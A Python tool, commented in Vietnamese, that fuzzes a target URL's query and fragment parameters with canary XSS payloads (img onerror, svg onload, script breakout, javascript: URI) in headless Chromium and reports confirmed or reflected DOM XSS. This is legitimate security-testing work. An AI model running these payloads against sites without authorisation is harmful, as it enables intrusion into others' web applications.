#!/usr/bin/env python3
"""Bộ thử DOM XSS bằng Chromium không giao diện, nhằm kiểm tra JavaScript có thực sự chạy.

Payload hiện trong HTML chưa chứng minh XSS: CSP, escape của framework hoặc đường dữ liệu chưa tới sink thực thi có thể vô hiệu hóa nó. Công cụ dùng Playwright chèn payload có marker riêng vào từng tham số và URL fragment, quan sát dialog, sink đã gắn hook, console hoặc DOM, rồi phân biệt thực thi với chỉ phản chiếu. Có thể chụp ảnh để lưu bằng chứng.

Tạo payload, dựng URL và phân loại sự kiện là phần không dùng browser, có unit test. Chỉ run() import Playwright và chạy trình duyệt, nên CI kiểm phần tính toán không cần cài browser.

Cách dùng:
  tools/dom_xss_harness.py 'https://app.target.com/search?q=test'
  tools/dom_xss_harness.py 'https://app.target.com/#name=x' --params q,name,redirect
  tools/dom_xss_harness.py URL --json --shot shots/domxss.png
"""
from __future__ import annotations

import argparse
import json
import sys
import uuid
from dataclasses import dataclass, asdict
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

USER_AGENT = "poirot/dom_xss_harness"

CONFIRMED, POSSIBLE = "[CONFIRMED]", "[POSSIBLE]"


def canary() -> str:
    """Marker riêng dễ tìm bằng grep, tránh nhầm với chuỗi tình cờ trên trang. Giữ ngắn vì một số sink cắt dữ liệu."""
    return "cbbx" + uuid.uuid4().hex[:10]


@dataclass
class Payload:
    marker: str          # Canary được payload mang theo.
    param: str           # Tham số hoặc điểm chèn mà payload nhắm tới.
    vector: str          # Tên dễ đọc của nhóm sink cần thử.
    raw: str             # Chính chuỗi payload.


def dom_payloads(param: str, marker: str) -> list[Payload]:
    """Tạo nhiều payload cho một điểm chèn, không dùng mạng. Mỗi payload có marker để nhận biết, thử inline handler, script, svg onload, URI javascript: và thoát khỏi thẻ đang có."""
    js = f"window.__cbbx&&window.__cbbx('{marker}');alert('{marker}')"
    return [
        Payload(marker, param, "img-onerror", f'"><img src=x onerror="{js}">'),
        Payload(marker, param, "svg-onload", f'"><svg onload="{js}">'),
        Payload(marker, param, "script-tag", f"</script><script>{js}</script>"),
        Payload(marker, param, "js-uri", f"javascript:{js}"),
        Payload(marker, param, "attr-breakout", f"' onmouseover='{js}' x='"),
    ]


def _split_fragment_params(fragment: str) -> dict[str, list[str]]:
    return parse_qs(fragment) if fragment and "=" in fragment else {}


def discover_params(url: str) -> list[str]:
    """Lấy tên tham số cần thử từ query và các khóa trong fragment, không dùng mạng."""
    parsed = urlparse(url)
    names = list(parse_qs(parsed.query).keys())
    names += [k for k in _split_fragment_params(parsed.fragment) if k not in names]
    return names


def inject(url: str, param: str, payload: str) -> str:
    """Trả URL đã đặt param thành payload, giữ vị trí ở query hay fragment. Đây là các nguồn dữ liệu đầu vào; cần theo mã trang tới sink mới xác định thực thi."""
    parsed = urlparse(url)
    frag_params = _split_fragment_params(parsed.fragment)
    if param in frag_params and param not in parse_qs(parsed.query):
        frag_params[param] = [payload]
        new_fragment = urlencode(frag_params, doseq=True)
        return urlunparse(parsed._replace(fragment=new_fragment))
    query = parse_qs(parsed.query)
    query[param] = [payload]
    new_query = urlencode(query, doseq=True)
    return urlunparse(parsed._replace(query=new_query))


@dataclass
class Finding:
    url: str
    param: str
    vector: str
    marker: str
    severity: str
    evidence: str
    screenshot: str = ""


def classify(url: str, payload: Payload, fired_markers: set[str], dom_html: str) -> Finding | None:
    """Phân loại một payload sau khi browser chạy:
    CONFIRMED: marker riêng phát qua kênh thực thi như dialog, hook window.__cbbx hoặc console.
    POSSIBLE: marker có trong DOM nhưng chưa có bằng chứng chạy, có thể chỉ phản chiếu hoặc đã bị CSP/escape chặn.
    None: không thấy marker, chưa có tín hiệu để ghi finding.
    """
    if payload.marker in fired_markers:
        return Finding(url, payload.param, payload.vector, payload.marker,
                       CONFIRMED, f"canary {payload.marker} executed via {payload.vector}")
    if payload.marker in (dom_html or ""):
        return Finding(url, payload.param, payload.vector, payload.marker,
                       POSSIBLE, f"canary {payload.marker} reflected but did not execute")
    return None


def run(url: str, params: list[str], timeout_ms: int, shot: str | None) -> list[Finding]:
    """Chạy Chromium headless qua từng cặp param/payload. Chỉ import Playwright khi cần để phần tính toán phía trên vẫn import được không cần browser."""
    try:
        from playwright.sync_api import sync_playwright  # noqa: WPS433 (lazy on purpose)
    except ImportError as exc:  # pragma: no cover - exercised only without the dep
        raise FileNotFoundError("playwright") from exc

    targets = params or discover_params(url)
    if not targets:
        raise ValueError("no parameters to test — pass --params or include ?query/#fragment in the URL")

    findings: list[Finding] = []
    with sync_playwright() as pw:
        browser = pw.chromium.launch(headless=True)
        for param in targets:
            for payload in dom_payloads(param, canary()):
                fired: set[str] = set()
                ctx = browser.new_context(user_agent=USER_AGENT, ignore_https_errors=True)
                page = ctx.new_page()
                # Nối các kênh quan sát thực thi với canary của payload.
                page.expose_function("__cbbx", lambda m, _f=fired: _f.add(m))
                page.on("dialog", lambda d, _f=fired: (_f.add(d.message), d.dismiss()))
                page.on("console", lambda msg, _f=fired: _f.add(msg.text))
                target_url = inject(url, param, payload.raw)
                try:
                    page.goto(target_url, timeout=timeout_ms, wait_until="load")
                    page.wait_for_timeout(400)  # Chờ các sink bất đồng bộ có thời gian chạy.
                    dom_html = page.content()
                except Exception as exc:  # noqa: BLE001 - a broken nav shouldn't kill the sweep
                    dom_html = ""
                    fired.discard("")  # Không có sự kiện thực thi nào.
                    print(f"[!] {param}/{payload.vector}: {type(exc).__name__}", file=sys.stderr)
                finding = classify(target_url, payload, fired, dom_html)
                if finding and finding.severity == CONFIRMED and shot:
                    try:
                        page.screenshot(path=shot)
                        finding.screenshot = shot
                    except Exception:  # noqa: BLE001
                        pass
                if finding:
                    findings.append(finding)
                ctx.close()
        browser.close()
    return findings


def _render(findings: list[Finding], as_json: bool) -> str:
    confirmed = [f for f in findings if f.severity == CONFIRMED]
    if as_json:
        return json.dumps({"confirmed": len(confirmed), "total": len(findings),
                           "findings": [asdict(f) for f in findings]}, indent=2)
    if not findings:
        return "[*] No DOM XSS: no canary reflected or executed."
    lines = [f"[*] {len(confirmed)} CONFIRMED, {len(findings) - len(confirmed)} possible"]
    for f in sorted(findings, key=lambda x: 0 if x.severity == CONFIRMED else 1):
        lines.append(f"    {f.severity} {f.param} via {f.vector}")
        lines.append(f"            {f.url}")
    if confirmed:
        lines.append("")
        lines.append("[+] CONFIRMED = the payload actually executed in-browser. Report-ready.")
    return "\n".join(lines)


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description="Confirm DOM XSS in a real headless browser.")
    ap.add_argument("url", help="target URL (include ?query and/or #fragment to seed params)")
    ap.add_argument("--params", help="comma-separated parameter names to fuzz")
    ap.add_argument("--timeout", type=int, default=10000, help="per-page navigation timeout ms")
    ap.add_argument("--shot", help="screenshot path for the first CONFIRMED hit")
    ap.add_argument("--json", action="store_true", help="JSON output")
    args = ap.parse_args(argv)

    params = [p.strip() for p in args.params.split(",")] if args.params else []
    try:
        findings = run(args.url, params, args.timeout, args.shot)
    except FileNotFoundError:
        print("[-] Playwright is not installed.\n"
              "    pip install playwright && playwright install chromium",
              file=sys.stderr)
        return 127
    except ValueError as exc:
        print(f"[-] {exc}", file=sys.stderr)
        return 2

    print(_render(findings, args.json))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
